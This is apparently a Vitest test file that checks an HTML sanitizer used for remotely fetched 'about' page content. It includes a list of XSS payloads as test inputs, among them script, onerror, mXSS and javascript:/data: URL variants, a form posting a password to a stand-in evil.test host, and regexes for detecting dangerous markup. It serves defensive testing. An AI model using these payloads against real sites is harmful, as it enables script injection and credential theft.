import { describe, it, expect, vi, beforeEach, afterEach } from "vitest";
import { ABOUT_HTML_URL, getAboutHtml, sanitizeAboutHtml } from "@/lib/aboutContent";

describe("sanitizeAboutHtml", () => {
  it("should convert JSX className to class", () => {
    const html = sanitizeAboutHtml('<p className="text-lg">Hola</p>');

    expect(html).toBe('<p class="text-lg">Hola</p>');
  });

  it("should replace JSX {\" \"} spacers with a space", () => {
    const html = sanitizeAboutHtml('<p>Con más de{" "}<span>5 años</span></p>');

    expect(html).toBe("<p>Con más de <span>5 años</span></p>");
  });

  it("should keep the allowed formatting tags", () => {
    const raw = '<h1 class="a">T</h1><p><strong>b</strong> <em>i</em></p><ul><li>x</li></ul><br />';

    expect(sanitizeAboutHtml(raw)).toBe('<h1 class="a">T</h1><p><strong>b</strong> <em>i</em></p><ul><li>x</li></ul><br />');
  });

  it("should keep safe links", () => {
    const html = sanitizeAboutHtml('<a href="https://github.com" target="_blank" rel="noopener">GitHub</a>');

    expect(html).toBe('<a href="https://github.com" target="_blank" rel="noopener">GitHub</a>');
  });
});

describe("getAboutHtml", () => {
  beforeEach(() => {
    vi.stubGlobal("fetch", vi.fn());
  });

  afterEach(() => {
    vi.unstubAllGlobals();
  });

  it("should fetch the remote HTML with ISR revalidation and return it sanitized", async () => {
    vi.mocked(fetch).mockResolvedValue({
      ok: true,
      text: async () => '<p className="x">Contenido</p><script>alert(1)</script>',
    } as Response);

    const html = await getAboutHtml();

    expect(fetch).toHaveBeenCalledWith(ABOUT_HTML_URL, { next: { revalidate: 3600 } });
    expect(html).toBe('<p class="x">Contenido</p>');
  });

  it("should return null when the response is not ok", async () => {
    vi.mocked(fetch).mockResolvedValue({ ok: false, text: async () => "" } as Response);

    expect(await getAboutHtml()).toBeNull();
  });

  it("should return null when the request fails", async () => {
    vi.mocked(fetch).mockRejectedValue(new Error("network"));

    expect(await getAboutHtml()).toBeNull();
  });
});

// Pruebas de vulnerabilidad (XSS): el HTML remoto se inyecta con dangerouslySetInnerHTML,
// así que nada ejecutable puede sobrevivir al sanitizador.
describe("sanitizeAboutHtml - XSS payloads", () => {
  const DANGEROUS_TAG = /<\s*(script|iframe|style|form|svg|img|object|embed|math|link|meta|base|input|button|textarea|noscript)\b/i;
  const EVENT_HANDLER = /\son[a-z]+\s*=/i;
  const DANGEROUS_URL = /(javascript|vbscript|data)\s*:/i;

  const expectSafe = (html: string) => {
    expect(html).not.toMatch(DANGEROUS_TAG);
    expect(html).not.toMatch(EVENT_HANDLER);
    expect(html).not.toMatch(DANGEROUS_URL);
  };

  it.each([
    ["script tag", "<script>alert(1)</script><p>ok</p>"],
    ["script with uppercase and attributes", '<SCRIPT type="text/javascript" src="https://evil.test/x.js"></SCRIPT>'],
    ["broken nested script", "<scr<script>ipt>alert(1)</scr</script>ipt>"],
    ["img onerror", '<img src="x" onerror="alert(1)">'],
    ["svg onload", '<svg onload="alert(1)"><circle /></svg>'],
    ["event handler on an allowed tag", '<p class="x" onmouseover="alert(1)">texto</p>'],
    ["event handler written in JSX style", '<p className="x" onClick="alert(1)">texto</p>'],
    ["iframe srcdoc", '<iframe srcdoc="<script>alert(1)</script>"></iframe>'],
    ["style tag", "<style>body{background:url(javascript:alert(1))}</style>"],
    ["style attribute", '<p style="background:url(javascript:alert(1))">texto</p>'],
    ["form action", '<form action="https://evil.test/steal"><input name="password"><button>Enviar</button></form>'],
    ["object/embed", '<object data="https://evil.test/x.swf"></object><embed src="https://evil.test/x.swf">'],
    ["meta refresh", '<meta http-equiv="refresh" content="0;url=javascript:alert(1)">'],
    ["base tag hijack", '<base href="https://evil.test/">'],
    ["mXSS via noscript", '<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>'],
    ["math/mglyph mXSS", "<math><mtext><table><mglyph><style><img src=x onerror=alert(1)></style></mglyph></table></mtext></math>"],
  ])("should neutralize %s", (_name, payload) => {
    expectSafe(sanitizeAboutHtml(payload));
  });

  // Aserción exacta: algunas variantes están codificadas con entidades HTML y una
  // regex sobre el texto no las detectaría. El enlace debe quedar sin href.
  it.each([
    ["javascript:", '<a href="javascript:alert(1)">clic</a>'],
    ["javascript: with spaces and uppercase", '<a href="  JaVaScRiPt:alert(1)">clic</a>'],
    ["javascript: with an encoded tab", '<a href="jav&#x09;ascript:alert(1)">clic</a>'],
    ["javascript: with html entities", '<a href="&#106;avascript:alert(1)">clic</a>'],
    ["vbscript:", '<a href="vbscript:msgbox(1)">clic</a>'],
    ["data:text/html", '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">clic</a>'],
    ["protocol-relative //", '<a href="//evil.test/phishing">clic</a>'],
  ])("should remove the href of a %s link", (_name, payload) => {
    expect(sanitizeAboutHtml(payload)).toBe("<a>clic</a>");
  });

  it("should drop the contents of script tags instead of leaving them as text", () => {
    expect(sanitizeAboutHtml("<p>hola</p><script>alert('xss')</script>")).toBe("<p>hola</p>");
  });

  it("should not allow attributes outside the allowlist (id, style, data-*)", () => {
    expect(sanitizeAboutHtml('<p id="x" style="color:red" data-x="1" class="ok">t</p>')).toBe('<p class="ok">t</p>');
  });

  it("should keep the escaping of text that looks like HTML", () => {
    expect(sanitizeAboutHtml("<p>&lt;script&gt;alert(1)&lt;/script&gt;</p>")).toBe("<p>&lt;script&gt;alert(1)&lt;/script&gt;</p>");
  });
});
